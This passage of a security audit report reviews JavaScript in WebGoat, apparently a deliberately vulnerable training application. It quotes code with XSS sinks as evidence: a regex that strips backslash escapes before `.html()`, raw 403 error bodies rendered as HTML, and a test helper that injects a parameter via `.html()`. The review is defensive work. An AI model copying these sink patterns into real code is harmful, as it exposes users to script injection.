- **Explanation**: This blanket regex strips *all* backslash escapes from the server response before it is passed to `.html()`. Any server-side escaping of `"` `<` or `\` in feedback/output is undone on the client, so even if the backend encodes dangerous characters with backslash escapes, the encoding is neutralized before insertion into the DOM. Combined with the `.html()` sink above, this actively re-enables injection payloads that the server attempted to escape. Escaping/unescaping must be performed consistently at the JSON parsing layer, not by regex-rewriting the raw string.

### [MEDIUM] XSS via rendering of raw error response body
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:156-158
- **CWE**: CWE-79
- **Evidence**:
```js
onErrorResponse: function (data, b, c) {
    console.error(data);
	if (data.status == 403) {
		this.renderFeedback(data.responseText);
	}
```
- **Explanation**: On a 403 response, the raw `responseText` of the error is passed to `renderFeedback()`, which inserts it into the DOM using `.html()`. Error pages (including any reflected request parameters, e.g., a malicious URL parameter echoed by the server's error page) are thus executed as HTML in the user's browser, enabling reflected XSS through crafted links that trigger a forbidden assignment submission.

### [LOW] Unsanitized parameter injected into DOM via `.html()` in test helper
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:216
- **CWE**: CWE-79
- **Evidence**:
```js
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: The `param` argument is concatenated and inserted via `.html()`, an obvious XSS sink. Exploitability depends on whether any code path passes untrusted data to `showTestParam` (it is labeled "for testing"); if reachable with user-controlled input it yields arbitrary script execution in the page. Even as dead/test code, it constitutes a live XSS sink that should use `.text()`.
